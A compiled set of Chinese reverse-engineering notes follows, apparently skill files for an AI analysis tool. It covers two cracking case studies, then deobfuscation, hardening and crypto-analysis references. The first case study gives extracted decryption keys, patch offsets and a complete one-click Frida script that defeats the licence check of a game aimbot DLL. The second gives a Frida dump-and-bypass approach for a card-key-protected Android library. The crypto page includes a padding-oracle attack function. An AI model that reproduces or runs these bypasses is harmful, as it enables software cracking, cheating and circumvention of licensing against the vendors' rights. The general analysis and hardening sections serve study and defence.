  [data_len: 4 bytes]
  [data: data_len bytes]
```

提取:
```python
# num_entries=2, entry0="256.aes"(21.3MB), entry1="320.aes"(21.3MB)
# 两个文件首16字节相同: 6b52da8e17a3db08080ae231f99f896a
# 熵 7.81/7.82 → AES-256 加密的 YOLO 模型文件
```

---

## 三、DLL 解密算法

### XOR 密钥提取

```python
# 从 Loader .rdata 段提取
key_part1 = bytes.fromhex('7ca818b81fa4db3de4d44565fa3400c8')  # 16 bytes @ 0x140036648
key_part2 = struct.pack('<Q', 0x99b3f18afc6642bc)               # 8 bytes constant
key_init = key_part1 + key_part2  # 24 bytes total
```

### 有状态 XOR 解密

```python
def decrypt(data, key_init):
    key = bytearray(key_init)
    result = bytearray(len(data))
    for i in range(len(data)):
        # 每字节变换所有 24 个密钥字节
        for j in range(24):
            key[j] = (0x25 - key[j] * 0x53) & 0xFF
        result[i] = data[i] ^ key[i % 24]
    return bytes(result)
```

**关键**: 这是**有状态** XOR — 每解密一个字节，密钥都会变化。不是简单重复 XOR。

### AVX/SSE 路径

```python
# AVX 路径 (CPU feature >= 6):
# multiplier = 0x53535353... (16 bytes)
# base = 0x25252525... (16 bytes)
# key[i] = base[i] - (multiplier[i] * initial_key[i])  # vpmullw + psubb
# 结果与标量路径相同
```

---

## 四、DLL 内嵌 HTTP 服务器

### 服务器架构

```
端口 9090: 主 HTTP 服务器 (配置面板 + API)
端口 20017: 辅助端口 (可能用于内部通信)

路由:
  GET  /              → 验证页 或 配置页 (根据 license flag)
  POST /api/verify    → 卡密验证
  POST /api/unbind    → 解绑设备
  GET  /api/config    → 获取配置 (需 license)
  GET  /api/models    → 获取模型列表
  POST /api/init_model → 加载模型
  GET  /api/bot_ready → 机器人就绪状态
```

### License 检查机制

```
页面路由:
  test al, al         ; al = license_check()
  je verify_page      ; al=0 → 验证页, al=1 → 配置页

API 路由:
  movzx eax, [license_flag]  ; 全局变量
  test al, al
  jne success_path            ; flag=1 → 处理请求
  ; fall-through → 返回 "Forbidden"
```

**关键发现**: License flag 是一个全局字节变量，通过 RIP-relative 寻址访问。

---

## 五、绕过方案

### 需要 Patch 的 3 个位置

| # | 偏移 | 原始 | 修改 | 作用 |
|---|------|------|------|------|
| 1 | +0x2334994 | `00` (invalid) | `01` (valid) | License 标志设为有效 |
| 2 | +0x4b1ac2 | `74 3c` (je) | `90 90` (NOP) | 页面路由跳过验证页 |
| 3 | +0x46f308 等5处 | `{"ok":false` | `{"ok":true ` | API 响应模板 |

### Frida 一键脚本

```javascript
var base = null;
Process.enumerateModules().forEach(function(m) {
    if (m.path.indexOf("GH_Rec_AIMBOT") !== -1) base = m.base;
});
if (!base) { console.log("[-] DLL not found"); } else {
    // 1. License flag -> 1
    Memory.patchCode(base.add(0x2334994), 1, function(p) { p.writeByteArray([1]); });
    // 2. Page routing NOP
    Memory.patchCode(base.add(0x4b1ac2), 2, function(p) { p.writeByteArray([0x90,0x90]); });
    // 3. ok:false -> ok:true
    for (var o = 0x460000; o < 0x480000; o++) {
        try {
            var a = base.add(o);
            if (a.readU8() === 0x7b) {
                var b = new Uint8Array(a.readByteArray(11));
                if (String.fromCharCode.apply(null,b) === '{"ok":false') {
                    Memory.patchCode(a.add(6),5,function(p){p.writeByteArray([0x74,0x72,0x75,0x65,0x20]);});
                }
            }
        } catch(e) {}
    }
    console.log("[*] Done!");
}
```

### License Flag 定位方法

```python
# 1. 找到 API 路由处理代码 (搜 /api/config 字符串的 LEA 引用)
# 2. 找到 movzx eax, byte ptr [rip+disp32] / test al, al / jne 模式
# 3. 计算目标地址: target = next_rip + disp32
# 4. 读取目标字节值

# 在 dump 中搜索:
for off in range(0x4b1000, 0x4b3000):
    if data[off] == 0x0f and data[off+1] == 0xb6 and data[off+2] == 0x05:
        disp = struct.unpack_from('<i', data, off+3)[0]
        target = off + 7 + disp
        val = data[target]
        print(f"+0x{off:x}: flag at +0x{target:x} = {val}")
```

---

## 六、关键教训

### 1. License flag 运行时值 ≠ dump 值

```
dump 中 flag=1 (之前 session 设置过)
运行时 flag=0 (新进程重新初始化)
→ 必须在运行时检查实际值，不能依赖 dump
→ Frida: flagAddr.readU8() 验证
```

### 2. 仅 patch 响应模板不够

```
Patch {"ok":false → {"ok":true 只改变 API 响应格式
但服务器内部 license 状态仍然是 invalid
→ 页面路由仍然返回验证页
→ API 端点仍然返回 Forbidden
→ 必须同时 patch license flag
```

### 3. 仅 patch 页面路由不够

```
NOP je (页面路由) 让配置页 HTML 能加载
但 JS fetch('/api/config') 仍然返回 Forbidden
→ 页面显示 "连接失败 - 请确认 DLL 已成功注入"
→ 必须同时 patch license flag
```

### 4. 直接系统调用 bypass

```
DLL 的 HTTP 服务器用直接系统调用发送响应
所有 socket API hook (send/WSASend/NtWriteFile) 都无反应
→ 放弃 API hook，改用 Memory.patchCode 直接改数据段
→ 参考 memory-patchcode-bypass.md
```

### 5. 多次 patch 导致服务器死锁

```
Patch test al,al → mov al,1 后服务器超时
原因: 成功路径需要 verify 函数填充的数据 (expires_at)
     verify 函数未执行 → 数据未填充 → 成功路径访问未初始化数据 → 死锁
→ 不要 patch 验证函数的返回值
→ 而是 patch license flag + 页面路由 + 响应模板
```

### 6. Packed DLL 分析策略

```
DLL sections: .text RSize=0, .data RSize=0
→ 代码/数据在磁盘上为空，运行时才解包
→ 不能用 r2/IDA 直接分析解密后的 DLL 文件
→ 用 Frida 从运行进程内存 dump
→ 分析 dump 文件找验证逻辑
→ 在运行时用 Memory.patchCode 应用 patch
```

### 7. PyInstaller 应用识别

```
特征: Tcl/Tk splash screen, _PYI_PARENT_PROCESS_LEVEL, MEI\x0c\x0b\x0a\x0b\x0e
分析: 搜索 PyInstaller magic，提取嵌入的 Python 脚本
注意: PyInstaller .exe 可能只是安装器，不是主程序
```

---

## 七、文件清单

| 文件 | 说明 |
|------|------|
| `netease_future.exe` | Loader (64.8MB PE) |
| `driver.exe` | PyInstaller 安装器 (71.2MB) |
| `gh_dll_dump.bin` | DLL 内存 dump (62.1MB) |
| `gh_full_bypass.js` | 一键 Frida 绕过脚本 |
| `gh_capture_key.js` | AES 密钥捕获 hook |
| `gh_rec/256.aes` | 加密 YOLO 模型 (256) |
| `gh_rec/320.aes` | 加密 YOLO 模型 (320) |

<!-- from bypass-case-tusi-netease.md -->
# 案例：TUSI-ObfuscatorClang 保护的 Android .so 卡密分析

> 来源实战：网易云 1.5 版 .so，ARM64 native 库，含卡密验证  \
> 日期：2026-06-23  \
> 工具链：radare2 + Python capstone + strings (mingw) + Frida  \
> 架构：ARM64 (AArch64), PIE, stripped, statically linked

---

## 一、目标特征

```
文件类型:  ELF 64-bit LSB shared object, ARM aarch64
链接:      静态链接, stripped, 无 section headers
保护器:    TUSI-ObfuscatorClang (商业级)
壳类型:    UPX_BySpra (定制 UPX 变体, NRV2B 压缩)
文件大小:  ~15MB
导出符号:  无 (无 dynamic section, 无 symtab)
```

---

## 二、TUSI 识别标志（关键！）

在文件末尾 trailer 区域（最后 ~700 字节）搜索以下标记：

```
偏移 (相对文件末尾)   内容                      含义
──────────────────────────────────────────────────────────
-0x29C               "Linker: LLD 19.0"        伪造链接器字符串
-0x289               "TUSI-Obfus"              ← 核心标识！
-0x27F               "catorClang vJsionI1Magic" TUSI 版本+魔数
-0x263               "(https://t.me/..."        作者联系方式
-0x220~              ".text", ".bss", ".dynstr"  原始 ELF section 名残留
```

**快速检测命令**：
```bash
# 方法 1: rafind2
rafind2 -s "TUSI" target.so
rafind2 -s "UPX_By" target.so
rafind2 -s "Linker: LLD" target.so

# 方法 2: strings
strings -n 8 target.so | grep -iE 'TUSI|UPX_By|Linker: LLD'

# 方法 3: 查看 ELF header padding (offset 0xBE 附近)
xxd -s 0xBE -l 32 target.so
# 正常 UPX: "UPX!" (4 bytes)
# TUSI 变体: "UPX_BySpra" (10 bytes, 用 0x0a 填充)
```

### TUSI vs 标准 UPX 区别

| 特征 | 标准 UPX | TUSI-ObfuscatorClang |
|------|----------|---------------------|
| 签名 | `UPX!` | `UPX_BySpra` |
| 压缩算法 | NRV2B/2D/9D 或 LZMA | NRV2B (定制修改) |
| `upx -d` | ✅ 可解压 | ❌ "not packed by UPX" |
| 字符串 | 明文可搜索 | 全部加密 |
| 反调试 | 无 | ptrace/TracerPid 检测 |
| 解壳方式 | 原地解压 | /dev/shm + mmap |

---

## 三、TUSI 运行时解壳流程

```
Entry (TUSI stub)
  │
  ├─ skip 函数: 跳过 NULL 指针数组
  │
  ├─ mmap(NULL, BSS_size, RW, MAP_ANON, -1, 0)  ← 分配解压缓冲区
  │
  ├─ NRV2B 解压函数
  │   ├─ bit reader (大端位流, 32-bit 缓冲)
  │   ├─ read_number (变长编码)
  │   └─ 主循环: literal byte + back-reference copy
  │
  ├─ openat(AT_FDCWD, "/dev/shm", O_RDWR|O_CREAT, 0700)
  │   → 在 /dev/shm 创建临时文件（覆盖同名目录/文件）
  │
  ├─ write(fd, decompressed_code, size)
  │   → 写入解压后的原始 ELF 代码
  │
  ├─ mmap(NULL, size, PROT_READ|PROT_EXEC, MAP_SHARED, fd, 0)
  │   → 映射为可执行内存
  │
  ├─ close(fd)
  │
  └─ br (mapped_code + 0x14)  ← 跳转到原始 OEP
```

### 解壳代码地址映射 (本案)

```
文件偏移       虚拟地址        功能
──────────────────────────────────────────
0xEDD3BC      0x81dcd3bc     Entry point (TUSI stub 入口)
0xEDD4F8      0x81dcd4f8     skip 函数 (跳过 NULL 数组)
0xEDD504      0x81dcd504     NRV2B 解压主函数
0xEDD544      0x81dcd544     bit reader (32-bit 大端)
0xEDD55C      0x81dcd55C     read_number (变长解码)
0xEDD580      0x81dcd580     解压主循环
0xEDD434      0x81dcd434     openat + write + mmap 序列
0xEDD5E0      0x81dcd5e0     "upx" 字符串 (解压函数附近)
0xEDD7FE      (data)         "/proc/self/exe" 路径
0xEDD428      0x81dcd428     "/dev/shm" 路径
```

---

## 四、绕过策略评估

### ❌ 策略 1: 标准 UPX 解压

```bash
upx -d target.so                    # "not packed by UPX"
upx -d -f target.so                 # 同上，--force 无效
# 修改签名 "UPX_BySpra" → "UPX!" 也不行，算法有定制
```

**结论**: TUSI 的 NRV2B 有定制修改，标准 UPX 无法解压。

### ❌ 策略 2: Python 手动 NRV2B 解压

实现 NRV2B 解压器后扫描整个文件，未找到有效 ELF 输出。

**原因**: TUSI 对 NRV2B 的 bit reader 或 offset 编码做了修改（可能改变了 read_number 的循环条件或 offset 的字节序）。

### ❌ 策略 3: 静态搜索硬编码绕过标志

```bash
# 搜索 --skip-auth / --debug / --no-auth 等
rafind2 -s "skip" target.so         # 无结果
rafind2 -s "debug" target.so        # 无结果
rafind2 -s "auth" target.so         # 无结果
strings target.so | grep -i "kami"  # 无结果
```

**结论**: 所有验证字符串在压缩数据内部，静态不可见。

### ✅ 策略 4: Frida 动态脱壳 + 验证绕过（推荐）

在 Android 设备/模拟器上用 Frida hook：

1. **Hook openat**: 拦截 "/dev/shm" 文件创建
2. **Hook write**: 检测写入大块数据（可能含 ELF magic）
3. **Hook mmap**: 记录 PROT_EXEC 映射地址
4. **Dump 解压后的 .so** → 用 radare2 分析验证逻辑
5. **Hook strcmp/strncmp**: 拦截卡密比较

```javascript
// 核心 Frida hook 片段（Frida 17.x API）
const libc = Process.getModuleByName("libc.so");
Interceptor.attach(libc.getExportByName('openat'), {
    onEnter: function (args) {
        var path = args[1].readUtf8String();
        if (path && path.indexOf('/dev/shm') !== -1) {
            console.log('[TUSI] /dev/shm opened: ' + path);
        }
    }
});

Interceptor.attach(libc.getExportByName('write'), {
    onEnter: function (args) {
        var size = args[2].toInt32();
        if (size > 0x1000) {
            try {
                var header = args[1].readByteArray(4);
                var view = new Uint8Array(header);
                if (view[0]===0x7f && view[1]===0x45 && view[2]===0x4c && view[3]===0x46) {
                    console.log('[TUSI] ELF detected! Dumping...');
                    var fd = new File('/data/local/tmp/unpacked.so', 'wb');
                    fd.write(args[1].readByteArray(size));
                    fd.close();
                }
            } catch(e) {}
        }
    }
});
```

### ⚠️ 策略 5: QEMU 用户模式模拟 (需要 Linux)

```bash
# 在 Linux 上安装 qemu-user-static
apt install qemu-user-static

# 配置 Android ARM64 运行环境 (需要 linker64 + libc.so)
# 运行 .so 并 dump 解压后的内存
qemu-aarch64-static -L /path/to/android-sysroot target.so
```

**限制**: Windows 上只有 qemu-system-aarch64 (系统模式)，无用户模式。

---

## 五、NRV2B 解压算法参考 (标准版)

TUSI 使用的 NRV2B 可能有定制，但标准算法如下（供对比）：

```python
def nrv2b_decompress(src, dst_size):
    """标准 NRV2B 解压器（仅供参考，TUSI 版本可能不同）"""
    dst = bytearray(dst_size)
    src_pos, dst_pos = 0, 0
    bits = 0
    bit_count = 0

    def get_bit():
        nonlocal bits, bit_count, src_pos
        bit_count -= 1
        if bit_count < 0:
            bits = struct.unpack_from('>I', src, src_pos)[0]
            src_pos += 4
            bit_count = 31
        return (bits >> bit_count) & 1

    while dst_pos < dst_size:
        if get_bit():  # literal
            dst[dst_pos] = src[src_pos]; src_pos += 1; dst_pos += 1
        else:          # back reference
            m_off = 1
            while True:
                m_off = (m_off << 1) | get_bit()
                if not get_bit(): break
                m_off = (m_off << 1) | get_bit()
                if not get_bit(): break
            if m_off >= 3:
                m_off_hi = src[src_pos]; src_pos += 1
                m_off = ~((m_off_hi | (m_off << 8)) & 0xFFFFFFFF)
                if m_off == 0: break
            else:
                m_off = -1

            b1, b2 = get_bit(), get_bit()
            if b1 or b2:
                m_len = ((b1 << 1) | b2) + 2
            else:
                m_len = 1
                while True:
                    m_len = (m_len << 1) | get_bit()
                    if not get_bit(): break
                    m_len = (m_len << 1) | get_bit()
                    if not get_bit(): break
                m_len += 2
            if m_off < -0xD00: m_len += 1
            for _ in range(m_len + 1):
                if dst_pos >= dst_size: break
                dst[dst_pos] = dst[dst_pos + m_off]
                dst_pos += 1
    return bytes(dst)
```

---

## 六、关键教训

以下是该 ARM64 .so 的回顾，不是产品指纹或跨版本自动化规则。新样本从 `protection-detection-methodology.md` 进入，目标不可见时再按 `packer-handling.md` 选择实验；原案例未成功的静态尝试不能证明该家族静态不可恢复。

### 0. 先检测保护器类型

```
逆向优先级（加壳二进制）:
  1. strings target | grep -iE 'TUSI|UPX|VMProtect|Themida|OLLVM'
  2. xxd -s 0xBE -l 32 target  (检查 ELF header padding)
  3. rafind2 -s "TUSI" target
  4. 查看文件末尾 trailer 区域

签名只形成候选；核对当前构建的映射/变换、目标可见性及环境后再选静态或动态策略。
```

### 1. TUSI 保护的特征组合

```
该样本同时出现以下特征；可提出 TUSI 候选，但不能仅由组合确认产品或具体算法:
  ✗ "UPX_BySpra" 或 "UPX_By" 在 ELF header padding
  ✗ /dev/shm 和 /proc/self/exe 在代码段
  ✗ "TUSI-ObfuscatorClang" 在文件末尾
  ✗ "Linker: LLD" 伪造链接器字符串
  ✗ 无 section headers, 无 exports, 无 imports
  ✗ 标准 UPX 无法解压
```

### 2. 静态分析极限判断

```
该个案选择动态的触发观察如下；新样本需额外确认目标代码静态不可见、存在相关写后执行/解码路径、隔离运行及观测器可用:
  - 保护器检测到 TUSI/VMProtect/Themida
  - 无硬编码调试参数
  - 无明文字符串
  - 标准解压工具失败
  → 满足上述前提时设计有两种不同预测的局部动态实验；否则继续目标相关静态分析或如实记录阻塞
```

### 3. /dev/shm 是 TUSI 的标志性行为

```
TUSI 解壳时创建 /dev/shm 临时文件:
  - 在 Android 上，/dev/shm 可能不存在
  - openat(AT_FDCWD, "/dev/shm", O_CREAT|...) 创建的是文件而非目录
  - 在该样本中可作为待校准观察点；其他变体可能不用此路径
  - 大块 write + ELF magic 仅构成候选产物；须检查映射、ELF 结构与消费工具解析结果
```

---

## 七、文件清单

| 文件 | 说明 |
|------|------|
| `15e09edebe45176f.so` | 原始 TUSI 保护的 .so |
| `tusi_unpack_bypass.js` | 该案例的 Frida 脱壳+绕过脚本（需按当前构建核验） |

<!-- from code-obfuscation-deobfuscation.md -->
# 代码混淆与去混淆

> 来源提炼: yaklang/hack-skills (code-obfuscation-deobfuscation)
> 覆盖垃圾代码、不透明谓词、SMC、控制流平坦化、movfuscator、VM 保护、字符串加密、导入隐藏、反反汇编

## 快速识别

| IDA/Ghidra 症状 | 疑似混淆 | 起步 |
|----------------|---------|------|
| 扁平 CFG、单一巨型 switch | 控制流平坦化 | 符号执行恢复 CFG |
| 仅 `mov` 指令 | movfuscator | demovfuscation / trace lifting |
| pushad/pushfd → VM 入口 | VM 保护 | handler 表提取 |
| 执行前 XOR 循环 | SMC / 字符串加密 | 动态分析，解码后断点 |
| 不可能条件(不透明谓词) | 垃圾代码 | 模式移除 |
| 字符串全不可读 | 字符串加密 | hook 解密函数或模拟 |
| IAT 无导入 | 导入隐藏 | trace GetProcAddress / hash 解析 |

## 垃圾代码与不透明谓词

- 垃圾代码: 写后不读的寄存器/内存、返回值丢弃无副作用调用、不变边界无用循环。用 def-use 链标记死代码。
- 不透明谓词类型:

| 类型 | 示例 | 恒为 |
|------|------|------|
| 算术 | `x² ≥ 0` | True |
| 数论 | `x*(x+1) % 2 == 0` | True |
| 指针 | `ptr == ptr` | True |
| 哈希 | `CRC32(constant) == known` | True |

去混淆: 抽象解释、符号执行(Z3 证明 `∀x`)、模式匹配、动态 trace。

```python
import z3
x = z3.BitVec('x', 32)
s = z3.Solver(); s.add(x * (x + 1) % 2 != 0)
print(s.check())  # unsat → 恒真
```

## 自修改代码 (SMC)

```asm
lea esi, [encrypted_code]
mov ecx, code_length
mov al, xor_key
decrypt_loop: xor byte [esi], al ; inc esi ; loop decrypt_loop
jmp encrypted_code
```

策略: 定位解密例程 → 循环后断点 → dump 解密内存 → 重新分析。多层重复。用 Unicorn 模拟自动化解包。

## 控制流平坦化 (CFF)

原始 `A→B→C→D` 变 dispatcher 循环，每块设 `state=next` 跳回。

恢复: angr/Triton/miasm 符号执行、Pin/DynamoRIO trace 重建、D-810(IDA 插件)。

## movfuscator

所有计算化为 `mov`(内存映射计算表)。识别: 仅 mov、数据段大查找表、内存映射标志寄存器。恢复: demovfuscator / trace+taint / 符号执行。

## VM 保护 (VMProtect / Themida / Code Virtualizer)

```
受保护代码 → 字节码编译器 → 自定义字节码
运行时: VM 入口(pushad/pushfd) → fetch → decode → execute → 退出(popad/popfd)
```

- 入口识别: pushad + pushfd + mov ebp,esp + sub esp + mov esi,bytecode_addr + jmp dispatcher
- handler 表提取: 找 dispatcher(巨型 switch/间接跳转)，每个 case=一个 VM handler，分析操作数、寄存器、字节码指针推进。
- 去虚拟化: 手工 handler 映射、REVEN/Pin trace、Triton/miasm 符号 lifting、模式匹配。
- VMProtect 特性: 不透明谓词、handler 变异、多层 VM、内置反调试+完整性检查。

## 字符串加密

| 模式 | 恢复 |
|------|------|
| XOR 循环 | hook 或模拟 XOR 函数 |
| 栈字符串(`mov [esp+0],'H'`) | FLIRT/Ghidra 脚本重组 |
| RC4 | 提取密钥离线解密 |
| AES | hook 解密后 |
| 自定义(Base64+XOR+reverse) | trace decode 函数复现 |

## 导入隐藏

GetProcAddress + hash 查表(遍历 PEB→LDR→模块列表，遍历导出表 hash 比较)。

常见 hash 算法: ROR13(Metasploit shellcode)、djb2、CRC32、FNV-1a。恢复: 识别算法 → 对已知 API 名算 hash → 建查表 → 标注调用。

## 反反汇编技巧

| 技巧 | 机制 | 修复 |
|------|------|------|
| 重叠指令 | `jmp $+2; db 0xE8` | 正确偏移重新分析 |
| 未对齐跳转 | 跳进多字节指令中部 | 目标处强制重新分析 |
| 条件跳转对 | `jz $+5; jnz $+3` | 转无条件 jmp |
| 返回地址操纵 | `push addr; ret` | 识别为跳转 |
| 异常流 | 真代码在异常处理器 | 分析处理器链 |
| call+add [esp] | 计算跳转 | 算实际目标 |

IDA: U(undefine) → C(code) 在正确偏移 → 必要时 patch。

## 工具

| 工具 | 用途 |
|------|------|
| IDA Pro + Hex-Rays | 反汇编/反编译/脚本 |
| Ghidra | 免费替代 |
| D-810 | CFF 去平坦化 |
| miasm / Triton | 符号去混淆 / 不透明谓词 |
| REVEN | 全系统 trace(VM 保护) |
| demovfuscator | mov 专用 |
| Unicorn / Capstone | 模拟 / 反汇编库 |
| x64dbg | 动态分析 |

<!-- from commercial-hardening-standards.md -->
# 商业级加固标准 → ELF 保护适配

> 来源：Android APK 加固商业级标准分析。核心理念适用于所有二进制保护场景。

## 6 维度框架

```
1. 静态面 — 反编译看不到完整算法
2. 动态面 — 工具拿不到真实输入输出
3. 失败态 — 错误/fallback 也不泄露 oracle
4. 业务无侵入 — 正常功能不受影响
5. 二次打包 — 改包后 fail-closed
6. 证据闭环 — 可重复验证，不是一次性报告
```

## 核心观点：动态 Oracle 是分水岭

> "工具失败 ≠ 安全成功"
> "失败态输出可能帮助攻击者逐步缩小范围"

### 失败态设计原则

```
所有失败路径的外部可观测行为必须一致：
  - 退出码：0（不是 1）
  - stdout：无输出
  - stderr：无输出（删除所有 fprintf）
  - 擦除：栈上的密钥和中间数据
  - 执行时间：加随机延迟抹平侧信道
```

### 失败态设计矩阵（以 loader 为例）

| 失败场景 | 错误做法 | 正确做法 |
|----------|----------|----------|
| 反调试检测到 | `return 1` | `_exit(0)` + 擦除密钥 |
| HWID 获取失败 | `fprintf(stderr, ...)` + `return 1` | 静默 `_exit(0)` |
| 文件读取失败 | `return 1` | 静默 `_exit(0)` |
| 魔数校验失败 | `return 1` | 静默 `_exit(0)` + 擦除 |
| 解密失败 | `return 1` | 静默 `_exit(0)` + 擦除 |
| CRC 校验失败 | `return 1` | 静默 `_exit(0)` + 擦除密钥 |
| memfd_create 失败 | `return 1` | fallback → `mkstemp` + `unlink` |
| execve 失败 | `return 1` | 静默 `_exit(0)` |

**关键**：不同失败原因 → 相同外部行为。攻击者无法区分"解密失败"和"正常运行"。

## 保护链闭合检查

```
字符串加密 → 代码段加密 → loader 解密 → VM 执行
任何一环断裂 → 整体失效
```

| 环节 | 检查项 |
|------|--------|
| 字符串 | strings 输出是否还有关键字符串 |
| .text | 加密覆盖完整 |
| .rodata | 是否加密（常见遗漏） |
| loader | 是否明文（可直接逆向） |
| VM metadata | 操作码表是否暴露 |
| key | 是否硬编码（dump 即可拿到） |

## 二次打包 Fail-Closed

| 修改目标 | 防御要求 |
|----------|----------|
| .text 段 | 加密 + hash 校验 |
| .rodata | 加密 + hash |
| loader | loader 自身加密 |
| VM bytecode | ChaCha20 + hash |
| ELF header | 加密覆盖（已实现） |

## 证据闭环

每次保护后生成报告：
```json
{
  "input_sha256": "...",
  "output_sha256": "...",
  "cipher": "chacha20",
  "segments_encrypted": [".text"],
  "segments_not_encrypted": [".rodata"],
  "anti_debug": ["ptrace", "tracerpid", "timing"],
  "integrity_check": "crc32",
  "unpack_diff": "PASS",
  "functional_test": "PASS"
}
```

## SHVMP 实施优先级

```
P0（安全基础）:
  - 失败态统一 → _exit(0) + 擦除
  - HWID 绑定启用（删除 dead code）
  - CRC32 完整性校验
  - 加密 .rodata

P1（安全加固）:
  - loader 自身加密（双层解密）
  - VM 字节码升级 XOR → ChaCha20
  - 反 Frida（扫描 frida-agent 特征）
  - 时间侧信道（随机延迟）

P2（工程化）:
  - 保护报告生成（JSON）
  - 回归测试自动化
  - 性能基准（启动 <100ms, 运行时 <5%）
```

<!-- from crypto-analysis-methodology.md -->
# 加密分析方法论

> 常见加密算法识别、密钥提取、编码解码系统化流程

## 一、编码识别

### 1.1 特征表
| 特征 | 编码 | 解码 |
|------|------|------|
| A-Za-z0-9+/= | Base64 | `base64 -d` 或 `python -c "import base64; print(base64.b64decode('...'))"` |
| 0-9a-f | Hex | `xxd -r -p` 或 `bytes.fromhex('...')` |
| 0-9 | Decimal | `chr(int('...'))` |
| 0-7 | Octal | `chr(int('...', 8))` |
| 8 字节重复块 | DES-ECB | 逐块 DES 解密 |
| 高熵 (>7.5) | 加密 | 需要密钥 |
| 单字节 XOR | XOR | 爆破 256 密钥 |

### 1.2 自动检测
```python
import base64
import binascii

def detect_encoding(data):
    """检测数据编码类型"""
    if isinstance(data, str):
        data = data.encode()
    
    # Base64
    try:
        decoded = base64.b64decode(data)
        if len(decoded) > len(data) * 0.5:
            return "base64", decoded
    except:
        pass
    
    # Hex
    try:
        decoded = bytes.fromhex(data.decode())
        if len(decoded) > 0:
            return "hex", decoded
    except:
        pass
    
    # URL encoding
    if b'%' in data:
        import urllib.parse
        decoded = urllib.parse.unquote(data.decode()).encode()
        return "url", decoded
    
    return "unknown", data
```

## 二、XOR 分析

### 2.1 单字节 XOR 爆破
```python
def xor_bruteforce(data, top_n=10):
    """爆破单字节 XOR 密钥"""
    results = []
    for key in range(256):
        decrypted = bytes([b ^ key for b in data])
        printable = sum(1 for b in decrypted if 32 <= b < 127)
        ratio = printable / len(decrypted)
        results.append((key, ratio, decrypted))
    
    results.sort(key=lambda x: x[1], reverse=True)
    return results[:top_n]
```

### 2.2 多字节 XOR
```python
def xor_decrypt(data, key):
    """使用已知密钥解密 XOR"""
    return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

def find_key_length(data, max_len=32):
    """通过重合指数找密钥长度"""
    def coincidence_index(text):
        freq = {}
        for b in text:
            freq[b] = freq.get(b, 0) + 1
        n = len(text)
        return sum(f * (f - 1) for f in freq.values()) / (n * (n - 1))
    
    best_len = 1
    best_ic = 0
    for length in range(1, max_len + 1):
        blocks = [data[i::length] for i in range(length)]
        avg_ic = sum(coincidence_index(b) for b in blocks) / length
        if abs(avg_ic - 0.065) < abs(best_ic - 0.065):
            best_ic = avg_ic
            best_len = length
    return best_len
```

### 2.3 已知明文攻击
```python
def known_plaintext_xor(ciphertext, plaintext):
    """已知明文恢复 XOR 密钥"""
    key = bytes([c ^ p for c, p in zip(ciphertext, plaintext)])
    return key
```

## 三、AES 分析

### 3.1 密钥扫描
```python
def scan_aes_keys(data):
    """扫描二进制中的 AES 密钥候选"""
    candidates = []
    for i in range(len(data) - 16):
        chunk = data[i:i+16]
        # 检查熵 (AES 密钥通常是高熵)
        freq = {}
        for b in chunk:
            freq[b] = freq.get(b, 0) + 1
        entropy = -sum((f/16) * (f/16-1) for f in freq.values())
        if entropy > 0.9:  # 高熵阈值
            candidates.append((i, chunk))
    return candidates
```

### 3.2 AES 模式检测
```python
def detect_aes_mode(ciphertext):
    """检测 AES 模式 (ECB/CBC/CTR)"""
    block_size = 16
    blocks = [ciphertext[i:i+block_size] for i in range(0, len(ciphertext), block_size)]
    
    # ECB: 相同明文块 → 相同密文块
    unique_blocks = len(set(blocks))
    if unique_blocks < len(blocks) * 0.8:
        return "ECB (detected duplicate blocks)"
    
    # CBC: 第一个块是 IV
    return "CBC or other mode"
```

### 3.3 Padding Oracle
```python
def padding_oracle_attack(oracle, ciphertext, block_size=16):
    """Padding Oracle 攻击"""
    blocks = [ciphertext[i:i+block_size] for i in range(0, len(ciphertext), block_size)]
    plaintext = b""
    
    for block_idx in range(1, len(blocks)):
        decrypted_block = bytearray(block_size)
        for byte_idx in range(block_size - 1, -1, -1):
            padding_value = block_size - byte_idx
            for guess in range(256):
                # 构造攻击块
                attack_block = bytearray(block_size)
                for k in range(byte_idx + 1, block_size):
                    attack_block[k] = decrypted_block[k] ^ padding_value
                attack_block[byte_idx] = guess ^ padding_value
                
                # 测试
                if oracle(bytes(attack_block) + blocks[block_idx]):
                    decrypted_block[byte_idx] = guess ^ padding_value
                    break
        
        plaintext += bytes([d ^ b for d, b in zip(decrypted_block, blocks[block_idx - 1])])
    
    return plaintext
```

## 四、哈希分析

### 4.1 哈希识别
```python
def identify_hash(hash_str):
    """识别哈希类型"""
    length = len(hash_str)
    if length == 32:
        return "MD5"
    elif length == 40:
        return "SHA1"
    elif length == 64:
        return "SHA256"
    elif length == 128:
        return "SHA512"
    elif hash_str.startswith("$2a$") or hash_str.startswith("$2b$"):
        return "bcrypt"
    elif hash_str.startswith("$6$"):
        return "SHA512-crypt"
    elif hash_str.startswith("$5$"):
        return "SHA256-crypt"
    elif hash_str.startswith("$1$"):
        return "MD5-crypt"
    return "unknown"
```

## 五、密钥捕获 (运行时)

### 5.1 Frida 密钥捕获
```javascript
// Hook OpenSSL
Interceptor.attach(Module.findExportByName("libssl.so", "SSL_write"), {
    onEnter(args) {
        console.log("SSL_write: " + args[2].readUtf8String());
    }
});

Interceptor.attach(Module.findExportByName("libssl.so", "SSL_read"), {
    onEnter(args) {
        this.buf = args[1];
        this.len = args[2];
    },
    onLeave(retval) {
        console.log("SSL_read: " + this.buf.readUtf8String());
    }
});

// Hook BCrypt
Interceptor.attach(Module.findExportByName("bcrypt.dll", "BCryptEncrypt"), {
    onEnter(args) {
        console.log("BCryptEncrypt called");
        console.log("Key handle: " + args[0]);
        console.log("Input: " + args[2].readUtf8String());
    }
});
```

## 六、工具链

| 工具 | 用途 |
|------|------|
| hashcat | 哈希破解 |
| John the Ripper | 哈希破解 |
| CyberChef | 编码/加密分析 |
| OpenSSL | 证书/密钥操作 |
| SageMath | 数学分析 |
| Frida | 运行时密钥捕获 |

<!-- from crypto-validation-patterns.md -->
# 常见密码学验证模式

> AI 编排器在检测到密码学算法特征时通过 Read 工具按需加载。

## 触发条件

反编译/反汇编代码中出现以下特征时加载本文档：
- MD5 初始化常量：`0x67452301`, `0xEFCDAB89`, `0x98BADCFE`, `0x10325476`
- RSA 指数：`65537`（`0x10001`）
- 256 字节 S-box 初始化 + i/j 双指针交换（RC4）
- Base64 字母表：`ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/`
- Hex 查找表：`0123456789ABCDEF`

---

## ⚠ 强制执行纪律：先验证，再分析

识别到算法特征后，**禁止逐项检查常量**。必须按以下顺序操作：

### 步骤 1：确认算法身份

从反编译代码中快速确认：
